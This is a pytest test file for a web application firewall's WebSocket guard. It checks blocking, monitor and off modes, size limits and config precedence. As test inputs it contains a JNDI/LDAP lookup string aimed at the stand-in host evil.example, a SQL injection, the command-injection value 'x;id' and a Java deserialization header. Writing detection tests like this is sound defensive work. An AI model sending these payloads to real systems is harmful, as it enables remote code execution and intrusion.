"""WebSocket messages, checked like request bodies, through a real Starlette app."""

import asyncio
import json
import logging

import pytest

from aiwaf.core.websocket import WebSocketGuard, inspect_message

starlette = pytest.importorskip("starlette")
from starlette.applications import Starlette  # noqa: E402
from starlette.routing import WebSocketRoute  # noqa: E402
from starlette.testclient import TestClient  # noqa: E402
from starlette.websockets import WebSocketDisconnect  # noqa: E402


async def echo(websocket):
    await websocket.accept()
    try:
        while True:
            await websocket.send_text("got " + await websocket.receive_text())
    except WebSocketDisconnect:
        pass


def client(mode="block", max_bytes=None):
    app = Starlette(routes=[WebSocketRoute("/ws", echo)])
    app.add_middleware(WebSocketGuard, mode=mode, max_bytes=max_bytes)
    return TestClient(app)


def test_ordinary_messages_pass_and_an_attack_closes_the_socket(caplog):
    with client().websocket_connect("/ws") as ws:
        ws.send_text("hello there")
        assert ws.receive_text() == "got hello there"
        ws.send_text(json.dumps({"q": "O'Reilly's guide"}))
        assert ws.receive_text().startswith("got ")
        with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
            ws.send_text(json.dumps({"q": "${jndi:ldap://evil.example/a}"}))
            with pytest.raises(WebSocketDisconnect) as closed:
                ws.receive_text()
    assert closed.value.code == 1008
    event = json.loads(caplog.records[0].getMessage())
    assert event == {"event": "aiwaf.websocket", "mode": "block", "path": "/ws", "rule": "rce_jndi_lookup"}
    assert "evil.example" not in caplog.text


def test_sql_and_command_injection_in_messages_are_found():
    for message in ["1 OR 1=1", "x;id", b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap"]:
        assert inspect_message(message) is not None, message
    assert inspect_message("ordinary text") is None
    assert inspect_message(None) is None


def test_monitor_logs_and_passes_and_off_checks_nothing(caplog):
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        with client("monitor").websocket_connect("/ws") as ws:
            ws.send_text("x;id")
            assert ws.receive_text() == "got x;id"
    assert json.loads(caplog.records[0].getMessage())["mode"] == "monitor"
    with client("off").websocket_connect("/ws") as ws:
        ws.send_text("x;id")
        assert ws.receive_text() == "got x;id"


def test_a_message_too_large_to_check_closes_with_1009():
    with client(max_bytes=64).websocket_connect("/ws") as ws:
        ws.send_text("a" * 500)
        with pytest.raises(WebSocketDisconnect) as closed:
            ws.receive_text()
    assert closed.value.code == 1009


def test_http_requests_pass_through_untouched():
    seen = []

    async def app(scope, receive, send):
        seen.append(scope["type"])

    asyncio.run(WebSocketGuard(app)({"type": "http"}, None, None))
    assert seen == ["http"]


def test_fastapi_exports_the_guard():
    import aiwaf.fast

    assert aiwaf.fast.WebSocketGuard is WebSocketGuard


def test_guard_inherits_app_profile_monitor_unless_overridden(monkeypatch, caplog):
    from types import SimpleNamespace
    from aiwaf.core import profiles

    monkeypatch.delenv("AIWAF_SQL_INJECTION_MODE", raising=False)
    monkeypatch.delenv("AIWAF_PROFILE", raising=False)
    monkeypatch.setattr(profiles, "_active", None)

    # AIWAF_PROFILE=monitor in env puts WebSocketGuard in monitor without disconnecting.
    monkeypatch.setenv("AIWAF_PROFILE", "monitor")
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        with client(mode=None).websocket_connect("/ws") as ws:
            ws.send_text("x;id")
            assert ws.receive_text() == "got x;id"
    assert json.loads(caplog.records[-1].getMessage())["mode"] == "monitor"

    # App-level AIWAF_PROFILE=monitor (via profiles.activate or app.state.aiwaf_config) also inherits monitor.
    monkeypatch.delenv("AIWAF_PROFILE", raising=False)
    app = Starlette(routes=[WebSocketRoute("/ws", echo)])
    app.add_middleware(WebSocketGuard)
    app.state.aiwaf_config = {"AIWAF_PROFILE": "monitor"}
    with caplog.at_level(logging.WARNING, logger="aiwaf.websocket"):
        with TestClient(app).websocket_connect("/ws") as ws:
            ws.send_text("x;id")
            assert ws.receive_text() == "got x;id"

    # Explicit AIWAF_SQL_INJECTION_MODE or explicit mode="block" overrides monitor profile.
    monkeypatch.setenv("AIWAF_PROFILE", "monitor")
    monkeypatch.setenv("AIWAF_SQL_INJECTION_MODE", "block")
    with client(mode=None).websocket_connect("/ws") as ws:
        ws.send_text("x;id")
        with pytest.raises(WebSocketDisconnect) as closed:
            ws.receive_text()
    assert closed.value.code == 1008

    monkeypatch.delenv("AIWAF_SQL_INJECTION_MODE", raising=False)
    with client(mode="block").websocket_connect("/ws") as ws:
        ws.send_text("x;id")
        with pytest.raises(WebSocketDisconnect) as closed:
            ws.receive_text()
    assert closed.value.code == 1008

    # App-level explicit AIWAF_SQL_INJECTION_MODE override also wins.
    app2 = Starlette(routes=[WebSocketRoute("/ws", echo)])
    app2.add_middleware(WebSocketGuard)
    app2.state.aiwaf_config = SimpleNamespace(get=lambda k, d=None: {"AIWAF_SQL_INJECTION_MODE": "off"}.get(k, d))
    with TestClient(app2).websocket_connect("/ws") as ws:
        ws.send_text("x;id")
        assert ws.receive_text() == "got x;id"


def test_the_apps_own_setting_outranks_the_environment(monkeypatch):
    from types import SimpleNamespace

    from aiwaf.core.websocket import resolve_websocket_mode

    monkeypatch.setenv("AIWAF_SQL_INJECTION_MODE", "block")
    flask_like = SimpleNamespace(config={"AIWAF_SQL_INJECTION_MODE": "monitor"})
    assert resolve_websocket_mode(app=flask_like) == "monitor"
    assert resolve_websocket_mode("off", app=flask_like) == "off"
    assert resolve_websocket_mode(app=SimpleNamespace(config={})) == "block"

